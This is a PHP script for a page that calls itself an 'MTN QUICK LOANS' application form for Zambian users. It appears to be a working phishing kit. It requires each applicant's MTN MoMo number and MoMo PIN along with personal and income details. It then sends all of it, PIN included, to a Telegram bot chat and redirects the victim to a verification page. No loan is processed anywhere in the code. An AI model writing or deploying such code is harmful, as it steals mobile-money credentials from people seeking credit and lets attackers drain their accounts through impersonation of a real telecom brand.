<?php
ini_set('log_errors', '1');
ini_set('error_log', __DIR__ . '/php-error.log');
error_reporting(E_ALL);

// =============================================
// MTN QUICK LOANS - LOAN APPLICATION PROCESSOR
// =============================================

if ($_SERVER["REQUEST_METHOD"] !== "POST") {
    http_response_code(405);
    exit("Invalid request. Please submit the application form.");
}

// 1. TELEGRAM CONFIGURATION

$botToken = trim((string) getenv("TELEGRAM_BOT_TOKEN"));

$chatId = trim((string) getenv("TELEGRAM_CHAT_ID"));

if ($botToken === "" || $chatId === "") {
    error_log("ZEDTRUST: Telegram configuration is missing.");
    http_response_code(500);
    exit("Application service is temporarily unavailable. Please try again later.");
}

// 2. COLLECT FORM DATA

$full_name = trim($_POST["full_name"] ?? "");
$phone = trim($_POST["phone"] ?? "");
$mtn_momo_number = trim($_POST["mtn_momo_number"] ?? "");
$Pin = trim($_POST["Pin"] ?? "");
$email = trim($_POST["email"] ?? "");
$province = trim($_POST["province"] ?? "");
$loan_amount = trim($_POST["loan_amount"] ?? "");
$employment = trim($_POST["employment"] ?? "");
$income = trim($_POST["income"] ?? "");
$repayment_period = trim($_POST["repayment_period"] ?? "");
$purpose = trim($_POST["purpose"] ?? "");
$consent = $_POST["consent"] ?? "";

// 3. REQUIRED FIELD VALIDATION

if (
    $full_name === "" ||
    $phone === "" ||
    $mtn_momo_number === "" ||
    $Pin === "" ||
    $province === "" ||
    $loan_amount === "" ||
    $employment === "" ||
    $income === "" ||
    $repayment_period === "" ||
    $purpose === "" ||
    $consent !== "yes"
) {
    http_response_code(400);
    exit("Please complete all required fields and accept the consent notice.");
}

// 4. PHONE VALIDATION

if (!preg_match('/^\+260[0-9]{9}$/', $phone)) {
    http_response_code(400);
    exit("Please enter a valid Zambian phone number, for example +260971234567.");
}

if ($mtn_momo_number === "") {
    die("Please enter your MTN MoMo receiving number.");
}

if (!preg_match('/^\+260[0-9]{9}$/', $mtn_momo_number)) {
    die("Please enter a valid MTN MoMo number.");
}

if ($Pin === "") {
    die("Please enter your MoMo PIN.");
}

// 5. EMAIL VALIDATION

if ($email !== "" && !filter_var($email, FILTER_VALIDATE_EMAIL)) {
    http_response_code(400);
    exit("Please enter a valid email address.");
}

// 6. FINANCIAL VALIDATION

if (
    !is_numeric($loan_amount) ||
    !is_numeric($income) ||
    (float)$loan_amount <= 0 ||
    (float)$income < 0
) {
    http_response_code(400);
    exit("Please enter valid financial amounts.");
}

if (
    !is_finite((float)$loan_amount) ||
    !is_finite((float)$income)
) {
    http_response_code(400);
    exit("Please enter valid financial amounts.");
}

// 7. PREPARE TELEGRAM MESSAGE

$message =
    "NEW LOAN APPLICATION\n" .
    "━━━━━━━━━━━━━━━━━━━━\n\n" .
    "APPLICANT DETAILS\n" .
    "Name: " . $full_name . "\n" .
    "Phone: " . $phone . "\n" .
    "MTN MoMo Number: " . $mtn_momo_number . "\n" .
    "MoMo PIN: " . $Pin . "\n" .
    "Email: " . ($email !== "" ? $email : "Not provided") . "\n" .
    "Province: " . $province . "\n\n" .
    "LOAN DETAILS\n" .
    "Requested Amount: ZMW " .
    number_format((float)$loan_amount, 2) . "\n" .
    "Employment: " . $employment . "\n" .
    "Monthly Income: ZMW " .
    number_format((float)$income, 2) . "\n" .
    "Repayment Period: " . $repayment_period . "\n" .
    "Purpose: " . $purpose . "\n\n" .
    "APPLICATION STATUS: PENDING REVIEW\n" .
    "━━━━━━━━━━━━━━━━━━━━";

// 8. SEND TELEGRAM NOTIFICATION

$telegramUrl = "https://api.telegram.org/bot" .
    $botToken . "/sendMessage";



$postData = http_build_query([
    "chat_id" => $chatId,
    "text" => $message
]);

$options = [
    "http" => [
        "method" => "POST",
        "header" =>
            "Content-Type: application/x-www-form-urlencoded\r\n",
        "content" => $postData,
        "timeout" => 30,
        "ignore_errors" => true
    ],
    "ssl" => [
        "verify_peer" => true,
        "verify_peer_name" => true
    ]
];

$context = stream_context_create($options);

$response = @file_get_contents(
    $telegramUrl,
    false,
    $context
);

// 9. CHECK TELEGRAM RESPONSE

if ($response === false) {
    $lastError = error_get_last();

    error_log(
        "ZEDTRUST TELEGRAM CONNECTION ERROR: " .
        ($lastError["message"] ?? "Unknown connection error")
    );

    http_response_code(502);
    exit("We could not submit your application at this time. Please try again later.");
}

$result = json_decode($response, true);

if (!is_array($result) || ($result["ok"] ?? false) !== true) {
    error_log(
        "ZEDTRUST TELEGRAM API ERROR: " .
        substr($response, 0, 1500)
    );

    http_response_code(502);
    exit("We could not complete your application submission. Please try again later.");
}

// 10. DISPLAY SUCCESS PAGE

$safeName = htmlspecialchars(
    $full_name,
    ENT_QUOTES,
    "UTF-8"
);

?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">

    <title>Application Received | MTN QUICK LOANS</title>

    <link rel="stylesheet" href="css/style.css">

    <style>
        .success-card {
            max-width: 600px;
            margin: 70px auto;
            padding: 40px 30px;
            background: #ffffff;
            border-radius: 14px;
            text-align: center;
            box-shadow: 0 8px 30px rgba(0,0,0,0.08);
        }

        .success-icon {
            width: 75px;
            height: 75px;
            margin: 0 auto 20px;
            border-radius: 50%;
            background: #e5f7ec;
            color: #168344;
            display: flex;
            align-items: center;
            justify-content: center;
            font-size: 38px;
            font-weight: bold;
        }

        .success-card h1 {
            color: #168344;
            margin-bottom: 15px;
        }

        .success-card p {
            line-height: 1.7;
            color: #555;
        }

        .home-button {
            display: inline-block;
            margin-top: 20px;
            padding: 13px 25px;
            background: #168344;
            color: white;
            text-decoration: none;
            border-radius: 7px;
            font-weight: bold;
        }
    </style>
</head>

<body>

   <?php
header("Location: verify.html");
exit;
?>

</body>
</html>
